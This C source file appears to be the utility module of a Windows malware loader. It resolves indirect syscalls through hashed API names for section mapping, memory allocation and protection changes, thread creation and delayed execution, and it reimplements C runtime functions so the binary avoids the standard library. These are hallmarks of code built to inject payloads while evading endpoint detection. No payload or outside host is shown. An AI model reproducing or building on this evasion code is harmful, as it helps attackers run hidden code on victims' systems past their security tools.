#include <Windows.h>
#include "Common.h"

BOOL InitIndirectSyscalls(OUT PNT_API Nt)
{

	if (Nt->bInit) return TRUE;
	if (!FetchNtSyscall(NtOpenSectionSDBM, &Nt->NtOpenSection)) {

		return FALSE;
	}
	if (!FetchNtSyscall(NtMapViewOfSectionSDBM, &Nt->NtMapViewOfSection)) {

		return FALSE;
	}
	if (!FetchNtSyscall(NtProtectVirtualMemorySDBM, &Nt->NtProtectVirtualMemory)) {

		return FALSE;
	}
	if (!FetchNtSyscall(NtUnmapViewOfSectionSDBM, &Nt->NtUnmapViewOfSection)) {

		return FALSE;
	}
	if (!FetchNtSyscall(NtAllocateVirtualMemorySDBM, &Nt->NtAllocateVirtualMemory)) {

		return FALSE;
	}
	if (!FetchNtSyscall(NtCreateThreadExSDBM, &Nt->NtCreateThreadEx)) {

		return FALSE;
	}if (!FetchNtSyscall(NtCloseSDBM, &Nt->NtClose)) {

		return FALSE;
	}
	
	if (!FetchNtSyscall(NtDelayExecutionSDBM, &Nt->NtDelayExecution)) {

		return FALSE;
	}
	

	Nt->bInit = TRUE;

	return TRUE;
}

SIZE_T StrlenA(LPCSTR str) {
	SIZE_T i = 0;
	while (str[i]) i++;
	return i;
}

SIZE_T WcslenW(LPCWSTR str) {
	SIZE_T i = 0;
	while (str[i]) i++;
	return i;
}

UINT32 SDBMHashCI(LPCSTR cString) {
	UINT32  uHash = 0;
	INT     i = 0;

	while (cString[i] != 0) {
		CHAR c = (cString[i] >= 'A' && cString[i] <= 'Z')
			? cString[i] + 32
			: cString[i];

		uHash = (UINT32)c +
			(uHash << 6) +
			(uHash << 16) - uHash;
		i++;
	}

	return uHash;
}


unsigned int GenerateRandomInt()
{
	static unsigned int state = 123456789;
	state ^= state << 13;
	state ^= state >> 17;
	state ^= state << 5;
	return state;
}


VOID Wcscat(IN WCHAR* pDest, IN WCHAR* pSource)
{

	while (*pDest != 0)
		pDest++;

	while (*pSource != 0) {
		*pDest = *pSource;
		pDest++;
		pSource++;
	}

	*pDest = 0;
}



VOID Memset(IN PVOID pDest, IN BYTE bVal, IN SIZE_T sLen) {
	PBYTE p = (PBYTE)pDest;
	while (sLen--) *p++ = bVal;
}

VOID Memcpy(IN PVOID pDestination, IN PVOID pSource, SIZE_T sLength)
{

	PBYTE D = (PBYTE)pDestination;
	PBYTE S = (PBYTE)pSource;

	while (sLength--)
		*D++ = *S++;
}


extern void* __cdecl memset(void*, int, size_t);

#pragma intrinsic(memset)
#pragma function(memset)
void* __cdecl memset(void* pTarget, int value, size_t cbTarget) {
	unsigned char* p = (unsigned char*)pTarget;
	while (cbTarget-- > 0) {
		*p++ = (unsigned char)value;
	}
	return pTarget;
}


extern void* __cdecl strrchr(const char*, int);

#pragma intrinsic(strrchr)
#pragma function(strrchr)
char* strrchr(const char* str, int c) {
	char* last_occurrence = NULL;
	while (*str) {
		if (*str == c) {
			last_occurrence = (char*)str;
		}
		str++;
	}

	return last_occurrence;
}